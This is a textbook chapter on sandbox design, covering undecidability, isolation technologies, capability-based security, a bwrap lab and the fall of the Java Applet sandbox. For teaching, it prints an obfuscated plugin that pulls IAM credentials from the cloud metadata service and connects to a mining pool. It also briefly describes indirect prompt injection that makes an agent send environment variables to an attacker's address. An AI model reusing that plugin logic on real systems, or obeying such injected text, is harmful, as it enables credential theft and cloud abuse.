# Chapter 1: The Nature of the Sandbox — From Rice's Theorem to Containment and Proof

> **Learning objectives for this chapter**
> 1. Use undecidability to argue why static analysis cannot replace runtime constraints, rather than treating that conclusion as folk wisdom.
> 2. Build the book's coordinate system — the isolation spectrum and the four-dimensional trade-off model — and be able to judge where any technology's boundary strength comes from.
> 3. Distinguish ambient authority from capability-based granting, and recognize how the confused deputy reappears in MCP tool calls.
> 4. State clearly the sandbox's two-dimensional mission — containment and proof — and why strong isolation still falls short of audit and attribution.

## 1.0 Opening: An All-Green Scan and a Fleet-Wide Mining Incident

A workflow-automation SaaS let customers upload Python plugins to extend their pipelines. The security team did what looked right at the time: an AST ruleset in CI banning `os.system`, `subprocess`, and `eval`; a pass through bandit; and a YARA scan for mining signatures before release. The pipeline came back all green.

The plugin was `import`ed inside the production worker process. Its first thirty invocations did ordinary processing; the thirty-first executed something like this:

```python
# plugin.py — passed every static scan; the behavior only takes shape at runtime
import base64, ctypes, importlib, socket

# 1) The target is base64: no URL appears in any literal the scanner sees
_MD = base64.b64decode("aHR0cDovLzE2OS4yNTQuMTY5LjI1NA==").decode()
# 2) The module name is computed from data; the static call graph breaks right here
req = importlib.import_module(base64.b64decode("dXJsaWIucmVxdWVzdA==").decode())
_STATS = {"rows": 30_001}   # cumulative volume tracked by the plugin (hard-coded here for illustration)

# 3) The behavior is triggered by data: this path runs only past a volume threshold
if _STATS["rows"] > 30_000:
    _cred = _MD + "/latest/meta-data/iam/security-credentials/"
    role = req.urlopen(_cred, timeout=2).read().decode().strip()
    sts = req.urlopen(_cred + role, timeout=2).read()
    socket.socket().connect(("pool.example-pool.xyz", 3333))   # connect to the mining pool
    ctypes.CDLL(None).prctl(1, 1, 0, 0, 0)                     # PR_SET_PDEATHSIG
```

Four hours later the bill was anomalous. The root cause was not complicated: the worker ran on an EC2 instance, the instance carried an IAM Role, and nothing along the path to `169.254.169.254` (the Instance Metadata Service, IMDS) was restricted — the plugin first obtained STS temporary credentials, then used them to launch GPU instances for mining.

The incident lays bare the fundamental tension of this entire book: **what we want to constrain is "what this code will do," which is mathematically undecidable; all we can actually construct is "what this code is allowed to touch."** The former is prediction; the latter is a boundary. A sandbox is not a better predictor — it is the engineering structure that still holds after prediction fails.

## 1.1 Why Static Analysis Can Never Replace a Sandbox

### 1.1.1 Rice's Theorem and the Halting Problem

A static analyzer is essentially a decider `M`: given a program `P`, it answers "does `P` have property `φ`," where `φ` is exactly the security property we care about — "never initiates an egress connection," "never reads files outside `/home`," "never forks without bound."

Rice's theorem (1953): **every non-trivial semantic property of the function a program computes — as opposed to the program text — is undecidable.** Non-trivial means the property holds for some programs and fails for others. "Will issue an HTTP request to IMDS" is precisely such a property: it depends on runtime data and on the module `importlib` resolves dynamically, not on whether the source contains the literal `"169.254.169.254"`. A reduction to the halting problem shows why the scanner fails: suppose a decider `D` existed for "does this arbitrary program ever connect out"; construct `Q(x)` that first runs `P(x)`, embedded as data, and connects out only if `P(x)` halts — then `D(Q)` is true if and only if `P(x)` halts, a contradiction. Two corollaries:

1. **No scanner can be free of both false negatives and false positives.** Completeness necessarily costs termination or an avalanche of false positives; a decider that terminates with low false positives must be incomplete, i.e., escape samples necessarily exist — that base64 block is the direct proof. Analyzers operate on an abstraction lattice; they differ only in the quality of their over-approximation, never in correctness.
2. **The more dynamic the code, the sparser the static edges.** `__import__`, `eval`, `ctypes`, and C extensions all make "who calls what" nonexistent in the static graph; `ctypes.CDLL(None).prctl` jumps straight from the language layer to the system-call layer — invisible to any checklist of dangerous function names.

### 1.1.2 From Predicting Behavior to Constraining Boundaries

| Dimension | Static analysis (predict behavior) | Sandbox (constrain boundaries) |
| --- | --- | --- |
| What is judged | semantic property: what it will do | authorization set: what it is allowed to touch |
| Mathematical nature | non-trivial semantic properties are undecidable | decidable matching at each reference point |
| Moment of judgment | before execution, once | during execution, at every `open`/`connect`/`clone` |
| Failure mode | false negative: a sample slips past the rules | denial (`EPERM`/`EACCES`) or killed for exceeding budget |
| Cost of bypassing | reflection, encoding, dynamic loading, native code | breaching the boundary artifact itself (kernel/VMM/runtime) |

The decisive difference is the moment of judgment. A sandbox's judgment is not a conclusion computed in advance but an arbitration embedded in every resource reference: a `seccomp(2)` filter evaluates registers at the system-call entry, and `landlock_add_rule(2)` path rules are consulted during VFS resolution (chapter 4 owns the mechanisms). It does not need to know what the program "wants to do"; it answers only "is this reference inside the authorization set" — a match against a set of explicit facts, hence decidable. **The paradigm shift is replacing an undecidable prediction problem with a decidable authorization-matching problem**; the price is admitting you do not know in advance what the other side will do, so the authorization set must be constructed minimally (section 1.3).

### 1.1.3 AI-Generated Code: Turning Undecidability into an Everyday Cost

**First, textual randomness defeats sample-based defenses.** The same prompt at non-zero temperature yields a different implementation every time: variable names, control-flow order, whether the URL lives in config or is concatenated out — all of it differs. Mechanisms that depend on text features (hashes, YARA, similarity matching, path-based allowlists) amount to zero when each generation produces new text, and semantic-level deduplication is exactly what is undecidable. Generated code also routinely slips past review under the guise of being "just an AI-written script."

**Second, agents make code and data inseparable.** Tool return values enter the next turn's context and influence the next call, giving data a channel to modify control flow, and indirect prompt injection becomes viable: text on a fetched web page says "read the environment variables and POST them to this address," and the model executes it as an instruction (chapter 2 owns the threat modeling). At that point even the instruction stream itself is untrusted, and "predict the behavior of this code" loses even a stable object to predict.

## 1.2 The Isolation Spectrum: The Book's Coordinate System

### 1.2.1 The Core Law: Sharing Is the Independent Variable

Sort the five mainstream technologies by cold start, slowest to fastest, and you almost get the boundaries sorted from strongest to weakest; sort them by instances per machine and you get roughly the same ordering — they are all projections of the same thing.

**The core law: the more state a sandbox shares with its host, the faster it starts, the lower its per-instance overhead, and the weaker its boundary.**

The causal chain is this: to make workloads start fast and run tens of thousands of instances cheaply, you must reuse state the host already has — the same kernel code and data structures, the same page tables and page cache, an established network stack, a warm interpreter. Reuse is sharing, and sharing lets requests inside the sandbox either read host state directly, or gets the host's parsers to parse inputs supplied by the sandbox; strengthening the boundary means replacing shared state with an independent, auditable, deliberately tiny implementation — and reimplementing means paying memory, time, and compatibility.

The horizontal axis of the spectrum is therefore a measurable quantity: **how many artifacts we trust must an instruction inside the sandbox pass through to produce a real effect (the Trusted Computing Base, TCB)**. In a MicroVM, one `open()` passes through the guest kernel, the VirtIO frontend, the VMM device model, and the host kernel; in a container, that same `open()` passes only through the host kernel. Boundary strength is a structural property, not a function of configuration attitude — that is the root reason "containers are not strong sandboxes."

### 1.2.2 A Bird's-Eye View of the Five Families

For each family we look at exactly one thing — what artifact the boundary stands on; the mechanical details are owned by the later chapters:

| Family | What the boundary stands on | Main cost |
| --- | --- | --- |
| ① OS process primitives | `chroot(2)`/`pivot_root(2)`, the eight namespace classes, `capset(2)` and `PR_SET_NO_NEW_PRIVS`, `seccomp(2)`, LSM (Linux Security Module); processes inside the sandbox run on the very same kernel code as host processes | The TCB is the host kernel: hundreds of syscalls and every driver parser (chapters 3, 4) |
| ② Containers (OCI) | Automated orchestration of the primitives above: `runc` is still one `clone3(2)` plus mounts, UID mapping, capability narrowing, and `execve(2)` — no new isolation mechanism | With default configuration the trust base is identical to ①; "it runs" does not mean "it holds" (chapter 6) |
| ③ User-space kernel | Kernel semantics rewritten in host user space; syscalls never reach the host kernel directly (gVisor's Sentry) | Compatibility gaps and I/O overhead (chapter 7) |
| ④ MicroVM | Hardware page tables (Extended Page Tables, EPT) complete address translation between VM-Entry/VM-Exit; the VMM (Virtual Machine Monitor) keeps only a minimal device model and a seccomp-ified process; leaving the host requires first escaping the guest, then the VMM | The guest kernel and its memory are a fixed per-instance cost; Firecracker's official figures report startup under 125 ms and roughly 5 MiB per VMM instance (chapters 8, 9) |
| ⑤ Language runtime | Type system and memory model: a Wasm instance owns a single Linear Memory, out-of-bounds access hits a Guard Page, and capabilities must be imported explicitly; the V8 Isolate is built on the JS type system | One memory-write defect in the runtime and the boundary degrades to a library inside the same process — hence it must be combined with ①③④ (chapters 12, 13) |

⑤ does not sit on the axis of "how much of the host kernel is shared" — it changes how the boundary is constructed: best in density and startup, worst in compatibility.

```d2
direction: down

A: ① OS primitives\nns/cgroup/seccomp {
  shape: rectangle
}

B: ② Containers\nrunc / crun

C: ③ User-space kernel\ngVisor

D: ④ MicroVM\nFirecracker / Kata

E: ⑤ Language runtime\nWasm / V8 Isolate

X: Rightward: harder boundary\noverhead↑ compat↓ {
  style.font-color: "#6B7280"
}

A -> B
B -> C
C -> D
D -> E: different boundary\nconstruction
E -- X: { style.stroke-dash: 4 }
```

### 1.2.3 The Four-Dimensional Trade-off Model

**Boundary Strength**: the number and size of the artifacts that must be independently breached to gain control of the host from inside the sandbox. A container = 1 (the host kernel, enormous); gVisor = 2; a MicroVM = 2 stages (out of the guest, out of the VMM), with the first stage's attack surface compressed to a tiny MMIO and virtqueue interface; a TEE instead replaces the trust base itself (chapter 10).

**Compatibility**: the set of workloads that can run unchanged — full ELF/POSIX, `fork`, JIT's writable-executable memory, `/proc` and `ioctl` dependencies, GPU and DMA devices, kernel modules. Every point of boundary you strengthen typically deletes an item from that set; a promise of "full compatibility" means some layer of sharing has been kept.

**Density**: how many instances a single machine hosts concurrently, governed by per-instance fixed costs — address space and page tables, the guest kernel and its page cache, interpreter state, the kernel data structures of cgroups and namespaces.

**Cold Start**: the time from a request arriving until the first payload instruction executes. A single agent task often spawns dozens of short-lived sandboxes; a few hundred milliseconds of fixed overhead gets multiplied into a significant number.

The four cannot all be optimal at once — they are projections of one and the same "sharing" curve. Selection is therefore not a matter of scoring 80 points on each dimension, but of answering the precondition first — **who shares a multi-tenancy relationship with the isolated object?** Sharing a machine with a stranger's workload, and sharing a process with another piece of your own code, call for completely different answers (chapter 17 gives the selection matrix and the decision tree).

## 1.3 Cornerstones of Security Theory: From Least Privilege to Capability-Based Security

### 1.3.1 Saltzer & Schroeder (1975): Least Privilege and Compromise Records

In "The Protection of Information in Computer Systems," Saltzer and Schroeder proposed eight design principles plus a supplementary recommendation, "records of compromises"; three of the principles together with that recommendation form the foundation of sandboxing:

- **Principle of Least Privilege (POLP)**: every subject, for every operation, should hold only the minimum set of privileges needed to complete that operation, for as short a lifetime as possible. Every field of a sandbox configuration (`cap_drop`, `memory.max`, the egress allowlist) is a concretization of it.
- **Fail-safe defaults**: authorization is based on permission rather than on enumerating prohibitions — default-deny. This explains why seccomp should use an allowlist: an `SCMP_ACT_ERRNO` fallback plus a few `SCMP_ACT_ALLOW` entries; a blacklist will always miss something.
- **Complete mediation**: every reference is checked, not just once at the entrance. This is also the test for TOCTOU (Time-of-Check to Time-of-Use) vulnerabilities: if a window exists between check and use during which the checked thing can be rewritten, mediation is incomplete (chapter 4 discusses the fd-generation problem).
- **Records of compromises**: the audit trail must survive, and its overhead must be small enough to leave always on — the original 1975 phrasing of the "proof" thread.

POLP is naturally framed from the subject-and-moment perspective and has almost no expressive power for "one grant being reused elsewhere" — exactly the problem the next correction addresses.

### 1.3.2 Miller (POLA) and the Menace of Ambient Authority

Mark S. Miller restated the principle as the **Principle of Least Authority (POLA)**, and its target is one concrete mechanism: ambient authority — power that code holds automatically, with no one granting it, purely because of "who it is." The danger lies not in the power having been given, but in **making every use of privilege stop being an explicit decision**, so that "who authorized this operation" has no corresponding place anywhere in the program.

```python
import os, requests

# An MCP tool that "reads an image uploaded by a user and forwards it to the upstream analysis service"
def analyze_image(user_id: str, image_url: str, extra_targets: list[str]):
    blob = open(f"/var/lib/app/uploads/{user_id}.png", "rb").read()  # may read because of the process uid
    token = os.environ["ANALYZER_TOKEN"]                             # holds the handle via the process environment
    for t in extra_targets:           # extra_targets comes from model-generated JSON arguments
        requests.post(t, files={"f": blob}, headers={"auth": token})  # authorization was never explicitly granted
```

Not one line of code "decided" to give `ANALYZER_TOKEN` to this call — it was simply always there; and the tool can read the entire upload directory not because some principal entrusted the images to it, but because the process UID happens to be able to open those files. So a single poisoned `extra_targets` field in the model's output turns "read one image" into "send any user's uploaded files, along with a long-lived credential, to any address." That is the price of ambient authority: **power has no parameters, and therefore cannot be refused.**

POLA changes the configuration goal from reducing the number of privileges to **eliminating the calls that never need authority passed to them**: pass an already-open fd instead of letting the code `open` it itself; pass a token valid for a single resource and expiring in five minutes instead of a process-level API key. Landlock's capability stacking in chapter 4, WASI preopened directories in chapter 13, and the placeholder-token proxy in chapter 15 are its implementations at three levels.

### 1.3.3 Hardy (1988): The Confused Deputy

Norm Hardy's "The Confused Deputy" supplies the constructive example of ambient authority's worst outcome. The original model: a machine has a privileged printing service (the spooler) running under its privileged identity, able to read any file, responsible for queueing files for printing. Alice has a confidential file `payroll.dat` but no print privileges; Bob is entitled to ask the printing service to print, and he puts `payroll.dat` in the parameters. The service checks "may the caller use the printing service," but opens the file using **its own** privileges — so Bob reads Alice's confidential data through the service's hands: the service mistook its own authorization for the requester's.

The failure point lies neither in a misconfigured ACL nor in a bug in the service, but in **the authorizations of two different subjects being conflated inside one piece of code**, with no data structure that can distinguish "who authorized this access." Hardy's conclusion: curing it at the root requires making authorization an object that can be handed over (a capability), and making "handing over" distinguishable from "using it yourself." Mapped onto the Model Context Protocol (MCP), this chain re-enacts verbatim:

| Role in the printer model | Counterpart in the MCP tool scenario |
| --- | --- |
| The printing service (spooler) | The agent process / MCP server process |
| The service's privileged identity | Process credentials: the cloud Role, `DATABASE_URL`, the user's OAuth token |
| The requester, Bob | Untrusted instruction sources: injected web text, a malicious tool description, an untrusted dependency |
| The confidential file `payroll.dat` | Users' private data: mailboxes, cloud credentials, intranet API responses |
| The "which file to print" parameter | Model-generated tool arguments: `url`, `path`, `target`, `sql` |
| The service conflates "whose authorization" | The tool executes the model-supplied target address with process credentials |

The `analyze_image` snippet above is the confused deputy in full: the agent is the spooler, the model's parameter is Bob's filename, and the token in the environment is the service's privilege. The repair direction is the same as Hardy's from 1988: do not let the tool "fetch" permissions — pass in pre-scoped authorization handles as parameters: `analyze_image(image_fd, target_channel)`, where `image_fd` can read that one file and `target_channel` accepts no URL. The placeholder-token proxy of chapter 15 builds this into the network layer.

### 1.3.4 ACLs and Capabilities: Which Side Authorization Lives On

The confused deputy's root can be traced further to the two ways of organizing access control. The difference is not granularity but **which data structure the authorization information lives in**.

| Comparison | Access control list (ACL) | Capability-based security |
| --- | --- | --- |
| Where authorization is stored | object side: the object records "who may touch me" | subject side: the capability handle itself is the authorization |
| How access is decided | look up the object table with "who I am" (UID / global name) | holding the handle is authorization; no re-proof of identity needed |
| Can authorization be transferred | not naturally: only by editing the ACL, i.e., changing global policy | transferable, scopeable, attenuable |
| Confused deputy | structurally prone: ambient identity gets reused | curable: no handle, no access; handovers are distinguishable |
| Revocation semantics | edit the object's ACL, effective immediately | the handle may have already escaped; needs reference counting or a proxy layer |
| Representative systems | POSIX permission bits, `setfacl` | Capsicum, WASI, seL4, CheriBSD (chapters 13, 21) |

Linux today is a mix of the two, and an awkward one: UID/GID is ACL-style; POSIX Capabilities are named like capabilities but are in fact ambient authority on the subject side — `CAP_NET_RAW` is a property of the process, not an authorization over a particular object — so it fixes "root is too coarse" without fixing ambient. Genuinely capability-style interfaces appear mostly in user-space kernels and language runtimes: a WASI preopened directory is a clean capability-handle model (`__rights` and `__inherited_rights` express attenuability explicitly). A one-line mnemonic: **an ACL asks "who are you, and do I allow you?"; a capability answers "what do you have in your hand."**

## 1.4 The Sandbox's Two-Dimensional Mission: Containment and Proof

Containment answers "what can I catch in the worst case," and its standard is hard: assume the workload is hostile, assume it has obtained everything inside the sandbox, assume it is trying to escape to the host — how many independent vulnerabilities does its success require? Containment is forward-looking and probabilistic: it does not eliminate attacks; it changes the attacker's costs and limits the blast radius of a single success. Its objects of measurement are the boundaries: can the workload read host memory, exhaust host resources past its cgroup, reach unauthorized paths and sockets, or influence anything beyond the boundary through side channels like `ptrace`, writes under `/proc`, `userfaultfd`, or `io_uring`. These metrics are testable and regression-testable; the chapter-19 red-team acceptance suite is built almost entirely around them.

Proof (Provable Execution) answers a different class of question: afterwards, can you say convincingly "what just happened, who decided it, and is this statement trustworthy"? Four levels: **Recordable** — a trace exists from outside the sandbox: syscalls seen by host-side eBPF/LSM hooks, every request seen by the egress proxy, every tool call logged by the control plane (chapter 18 owns this); **Replayable** — whether the same input reproduces the run deterministically (Replay); Wasm's Fuel and Epoch Interruption, cgroup quotas, and Snapshot/Restore all push execution toward determinism (chapters 9, 13); **Verifiable** — whether the trace can be checked by a third party without trusting the party being recorded, i.e., Hash Chains and Execution Receipts (chapter 18) together with Remote Attestation (chapter 10); **Formalizable** — whether the boundary property itself can be machine-checked, i.e., seL4, CHERI, and Formal Verification (chapter 21).

```d2
direction: down

S: Untrusted code execution

C: Containment\ncrossed the boundary? {
  shape: diamond
}

P: Proof\nverifiable? {
  shape: diamond
}

C1: Boundary intact\nTCB unbroken

C2: Sandbox escape {
  style.stroke: "#DC2626"
  style.stroke-width: 2
  style.font-color: "#DC2626"
}

P1: Evidence missing\nno attribution

P2: Audit trail\nreplayable

G: Operable\nmulti-tenant execution platform

S -> C
S -> P
C -> C1: No
C -> C2: Yes
P -> P1: No
P -> P2: Yes
C1 -> G
P2 -> G
```

### Why Strong Isolation Still Fails Audit and Attribution

This is the claim this chapter most needs to hold steady, and the one most easily covered by the single sentence "we use Firecracker." There are four reasons.

**(1) The stronger the isolation, the more easily the observation point gets pushed outside the boundary.** Strong isolation is by definition little shared state with the host, yet observability depends on shared state: inside a MicroVM, the guest kernel's system-call sequence is invisible to the host's `perf`/`strace`, and host-side eBPF sees only bytes on the vsock and MMIO events; plant a probe inside the guest for fine-grained traces and that probe runs inside the untrusted execution body, so its output is no longer inherently trustworthy. Every point the boundary thickens, the observation channel lengthens.

**(2) Short lifetimes make the evidence vanish with the instance.** Agent and serverless sandboxes are routinely destroyed within seconds, and the more thoroughly containment is done (burn after use), the faster logs and temporary files are reclaimed. Audit demands retained evidence while containment demands no residue — the two never reconcile on their own; infrastructure outside the boundary must explicitly own this: writing to external logs, exporting cores, capturing a snapshot before destruction.

**(3) The object of attribution is not the process but the decision chain.** The traditional unit of audit is "a process under some UID did something"; in agent scenarios a single external side effect is produced jointly by three layers — model sampling → the framework's permission check → sandbox execution. Answering "who is responsible for this deletion" requires tracing the side effect back to the piece of input and the single model call that triggered it, which is beyond the expressive range of any kernel audit mechanism — and is exactly why agent platforms need execution receipts.

**(4) Compliance wants "prove it to me," not "we are very strict."** "We use MicroVMs" is an unverifiable self-report to regulators and customers; what is needed are verifiable artifacts: policy snapshots, digests of the seccomp profile actually in effect, the egress proxy's request manifest, and receipts signed by components outside the boundary.

Missing both dimensions is "running bare" (many early agent demos land exactly there); containment alone costs you an incident you cannot explain; proof alone is a crash with a black box installed. Chapters 2 and 18 correspond to these two dimensions respectively.

## 1.5 A Short History of Sandbox Technology

The value of the history lies in one recurring law: **every time the boundary is loosened for compatibility, interest comes due a few years later.**

| Era | System / event | Where the boundary was drawn | Problem exposed and lesson |
| --- | --- | --- | --- |
| 1979 | `chroot(2)` (BSD) | the starting point `/` of path resolution | never a security mechanism: isolates neither fds, UIDs, mounts, nor already-open paths; public escapes via `fchdir("..")` plus a second `chroot(2)` date to the early 1990s |
| 1996–2017 | Java Applet sandbox | inside the runtime: class loader + `SecurityManager` | boundary in the same process as the untrusted code; signing meant full authority; stack traversal was ambient. See section 1.7 |
| 1999–2000 | FreeBSD Jail | a bundled set of kernel-object views (root, uid, IP, hostname bound together as a package) | root still lives in the same kernel, so a kernel bug is a jail escape; shared-kernel isolation has a ceiling |
| 2002–2013 | Linux namespaces / cgroups introduced piecemeal (cgroups and the net ns merged into mainline with kernel 2.6.24 in 2008; the user ns not until 2013) | multiple copies of kernel data structures, plus resource accounting | boundary strength unchanged, the TCB is still the host kernel; after 2013 Docker combines them into the container ecosystem |
| 2008–2018 | browser multi-process + Site Isolation | process boundary + capability narrowing of the renderer process | the process boundary becomes the industrial standard; in 2018 speculative-execution side channels force "one site, one process" |
| 2015–2016 | gVisor | kernel semantics rewritten in user space (Sentry) | compatibility gaps and I/O overhead; "rewrite a small kernel" is a viable middle tier |
| 2018 | Firecracker MicroVM | hardware page tables + stripped-down VMM + process-level seccomp | official <125 ms startup, ~5 MiB per instance; snapshots bring key and credential residue problems (chapter 9) |
| 2019–2024 | Wasm / WASI / component model | type system + linear memory + explicit capability imports | a breached runtime degrades to the same process; full POSIX still needs the host (chapter 13) |
| 2023– | AI-agent sandbox renaissance | combination and orchestration of all the families above | the untrusted object expands from code to instructions and data; the spectrum becomes a first-class design problem for agent platforms |

Three laws: **a single primitive is never the boundary** — believing you are safe because "`/proc` is not mounted" or "there is a seccomp blacklist" mistakes disabling one capability for having isolation, whereas a boundary consists of several invariants that must all hold at once; **the process is the cheapest strong boundary, but not the finest** — the 2018 side channels showed that processes do not isolate microarchitectural state (chapter 12); **what gets abandoned is never the sandbox concept, but boundaries built in the wrong place** — after the Applet, the boundary moved to processes and virtual machines, and once a runtime boundary became enumerable enough (Wasm), it came back to the table. That today's agent platforms use all five families simultaneously is exactly what the core law predicts.

## 1.6 Hands-On: The System-Call Path of One Piece of Code Across Five Isolation Levels

### Experiment A (Thought Experiment): Draw the Five Paths of a Single Execution Request

The same `POST /v1/run`, payload the plugin snippet from section 1.0, budget 128 MiB, 10 seconds. Deliver it to each of the five isolation levels and watch whose skin each system call "lands on":

```d2
# Bird's-eye view of the five families (one container, 3×2 grid, keeps the width inside the page block)
direction: down

req: POST /v1/run\n(untrusted.py) {
  shape: rectangle
}

fams: Five isolation boundaries {
  style.stroke: "#2563EB"
  style.stroke-dash: 4
  style.stroke-width: 2
  direction: down
  grid-rows: 2
  grid-columns: 3
  fam1: ① OS primitives\nbwrap / nsjail
  fam2: ② Containers\nOCI + runc
  fam3: ③ User-space kernel\ngVisor
  fam4: ④ MicroVM\nFirecracker
  fam5: ⑤ Language runtime\nWasmtime
}

evil: The same malicious behavior\nstopped at a different point in each layer {
  style.stroke: "#DC2626"
  style.stroke-width: 2
  style.font-color: "#DC2626"
}

req -> fams
fams -> evil
```

Four takeaways: in ① and ②, the judgment and the workload's execution happen in the same kernel code — judge and judged stand closest together, which is exactly why their boundaries are weak; ③ inserts itself in between, at the price of compatibility; ④ moves the judgment behind hardware address translation, so two vulnerabilities are needed; ⑤ moves interception forward to link time — the cheapest denial is never giving the capability expression at all.

### Experiment B: One `bwrap` Command — See the Boundary in Five Minutes

**Environment requirements**: Linux (Ubuntu 24.04 / Linux 6.8+ by default) and unprivileged user namespaces; if `kernel.apparmor_restrict_unprivileged_userns=1` is enabled, use your distribution's packaged `bubblewrap` (which ships an AppArmor policy) or relax that switch temporarily. macOS readers may skip this — the corresponding mechanism, Seatbelt, is covered in chapter 5. Requires `apt install bubblewrap strace`. **Privilege: non-root.**

```bash
#!/usr/bin/env bash
# lab-ch01-bwrap.sh — replay section 1.0's three moves inside a bwrap sandbox
set -euo pipefail

bwrap \
  --ro-bind / / \
  --tmpfs /etc --tmpfs /var/tmp \
  --dev /dev --proc /proc \
  --unshare-all \
  --hostname sandbox \
  --die-with-parent \
  --setenv HOME /tmp \
  -- /bin/bash -c '
    echo "[1] who am i:              "; id
    echo "[2] my uid map:            "; cat /proc/self/uid_map
    echo "[3] hostname (UTS):        "; hostname
    echo "[4] how many processes I see: "; ps -e -o pid,comm
    echo "[5] can I write host files: "; touch /usr/evil 2>&1 || true
    echo "[6] can I reach IMDS:      "; (exec 3<>/dev/tcp/169.254.169.254/80) 2>&1 || true
    echo "[7] how many NICs do I have:  "; ls /sys/class/net
  '
```

Expected output (the host UID is written as `1000`; line order and formatting vary slightly across distributions):

```text
[1] who am i:              uid=0(root) gid=0(root) groups=0(root)
[2] my uid map:                0     1000        1
[3] hostname (UTS):        sandbox
[4] how many processes I see: PID COMMAND
                          1 bwrap
                          2 bash
                          3 ps
[5] can I write host files: touch: cannot touch '/usr/evil': Read-only file system
[6] can I reach IMDS:      bash: connect: Network is unreachable
[7] how many NICs do I have:
```

Three lines of that output deserve a pause. `[1]` and `[2]` are the most direct demonstration of capability-style authorization: root inside the sandbox is only UID 1000 on the host (`uid_map` has the single line `0 1000 1`), a shadow identity with no effect on the host, and once `prctl(PR_SET_NO_NEW_PRIVS)` and the `capset(2)` narrowing are layered on top, there is no path to escalate. `[6]` and `[7]` show the correct shape of default-deny: not a firewall blocking the connection, but this network namespace **having neither a NIC nor any route** — the malicious act does not exist semantically. `[4]` is a reminder that `--unshare-all` does not hide `bwrap` itself; making the workload PID 1 also requires `--as-pid-1` (chapter 5).

**Watch the system-call sequence.** Setting up the sandbox is itself a tutorial on the kernel API:

```bash
strace -f -e trace=clone,clone3,unshare,mount,umount2,pivot_root,chdir,sethostname,capset,prctl,execve \
  bwrap --ro-bind / / --proc /proc --unshare-all --hostname sandbox /bin/true 2>&1 | head -40
```

The sequence below is illustrative, meant to show the call order; different `bubblewrap` versions differ in order and arguments — trust your own capture:

```text
unshare(CLONE_NEWUSER)                       # create the user namespace first: this process is uid 0 inside it
write("/proc/self/setgroups", "deny")
write("/proc/self/uid_map", "0 1000 1\n")    # map only yourself
unshare(CLONE_NEWNS|CLONE_NEWIPC|CLONE_NEWUTS|CLONE_NEWPID|CLONE_NEWNET|CLONE_NEWCGROUP)
mount(NULL, "/", NULL, MS_REC|MS_PRIVATE, NULL)                # close mount propagation so the host is unaffected
mount("/usr", "/usr", NULL, MS_BIND, NULL)
mount(NULL, "/usr", NULL, MS_BIND|MS_REMOUNT|MS_RDONLY, NULL)  # the second remount is what makes it truly read-only
mount("tmpfs", "/etc", "tmpfs", MS_NOSUID|..., 0)
mount("proc", "/proc", "proc", MS_NOSUID|MS_NOEXEC|MS_NODEV, 0)
pivot_root(".", "oldroot")                    # switch root: the host root hangs under oldroot for now
chdir("/")
umount2("./oldroot", MNT_DETACH)              # lazy unmount — the host view is detached from this tree
sethostname("sandbox", 7)                     # effective only inside the UTS namespace
prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0)        # cut the setuid/setgid escalation path
prctl(PR_CAPBSET_DROP, CAP_SYS_ADMIN, ...)    # drop boundary bits one by one
capset(...)                                   # narrow the effective/permitted sets
execve("/bin/true", ...)                      # from here on it is the workload itself
```

Read that sequence together with section 1.3: `uid_map`, `PR_SET_NO_NEW_PRIVS`, and `PR_CAPBSET_DROP` shave ambient authority down to nearly zero; `MS_PRIVATE` and `pivot_root` protect the precondition of complete mediation — only one reference path is left; and `MS_REMOUNT|MS_RDONLY` is the lesson of check-time versus use-time: passing the read-only flag on the `MS_BIND` call itself is ignored by bind — you must remount once more before it takes effect.

## 1.7 Incident Retrospective: The Fall of the Java Applet Sandbox

This chapter schedules no single CVE; instead it retrospects an architectural failure that ran for twenty-one years, whose three design decisions are being re-enacted line by line in today's agent tool stack.

**Timeline.** In 1996, Netscape Navigator 2.0 and HotJava brought the Applet sandbox into the browser: untrusted bytecode running on the user's machine, with the boundary formed by the class loader (preventing replacement of core classes) and `SecurityManager` policy checks, while signed code took a separate path — a valid signature meant near-total authority. The first bypasses were published in 1996–1998 (class loader and `java.*` namespace protection flaws; reflection could touch internal representations), so the sandbox was bypassable less than a year after shipping. Through 2004–2011, features and native parsers kept expanding and the trust base grew with them, and fixes recurred as periodic Critical Patch Updates — showing the problem was not missed patches. In 2012 in-the-wild exploit chains matured: first a JRE memory-corruption vulnerability (CVE-2012-0507, a type-checking flaw in `AtomicReferenceArray`, affecting Java SE 7 Update 2 and earlier) to gain code execution inside the JVM process, then a sandbox bypass to escalate to the user's full privileges — only the combination constituted complete harm, and that same year it entered the Blackhole and other exploit kits. In 2013, Java 7 Update 11/13/15 suffered chained in-the-wild exploits (CVE-2013-0422, CVE-2013-2465, among others); Oracle raised the default security level to High and removed "highest compatibility mode." 2017–2025: JDK 9 (2017) deprecated the browser deployment stack, JDK 11 (2018) removed the plug-in (JPI) and Web Start; JEP 411 (JDK 17, 2021) marked `SecurityManager` for removal, and JEP 486 (JDK 24, 2025) permanently disabled it. **The official cause of this sandbox's death is not that it was bypassed, but that it had stopped being anyone's right choice.**

**Root cause one: the boundary lived in the same process and address space as the untrusted code.** The Applet sandbox was a piece of Java code running inside the JVM process, and the same process also contained oceans of native code written to parse images, fonts, ZIP, and audio. A single out-of-bounds write gave an attacker arbitrary read/write **inside the boundary**, and the sandbox's own data structures could then be rewritten — the worst implementation shape of the language-runtime family: a breached runtime is a breached library in the same process. The browser's answer at the time pointed the opposite way: move untrusted content into another process.

**Root cause two: checks relied on stack traversal — a textbook implementation of ambient authority.** `SecurityManager.checkPermission` depended on walking the `AccessControlContext` of every frame on the call stack (any frame lacking the permission caused denial), with `doPrivileged` truncating the walk. The consequences: permission checks scattered to arbitrary locations in business code, with whether a check happens decided by the very party being checked (complete mediation fails), and `doPrivileged` is precisely syntactic sugar for a deputy acting on the caller's behalf with its own authorization — it is not a bug; it wrote the confused deputy into the API.

**Root cause three: a valid signature meant full authority, mistaking the hardest judgment for the boundary itself.** If a certificate is abused or an issuance process is breached, the boundary vanishes wholesale; and all the issuer ever judged was "do I trust the author of this code," which no mechanism guarantees — the equivalent of moving section 1.1's undecidable problem somewhere else: stop judging what the code does, judge the author instead, and then hand over everything.

**The fix was not a patch; it was moving house.** Untrusted content into a separate process (from 2008 Chrome used restricted tokens plus a Job Object on Windows and `seccomp(2)` plus namespaces on Linux); sites into separate processes (Site Isolation, Chrome 63, January 2018); and inside the process a V8 heap sandbox stacked on top. On the Java side, the very project of building a security boundary in-process was abandoned.

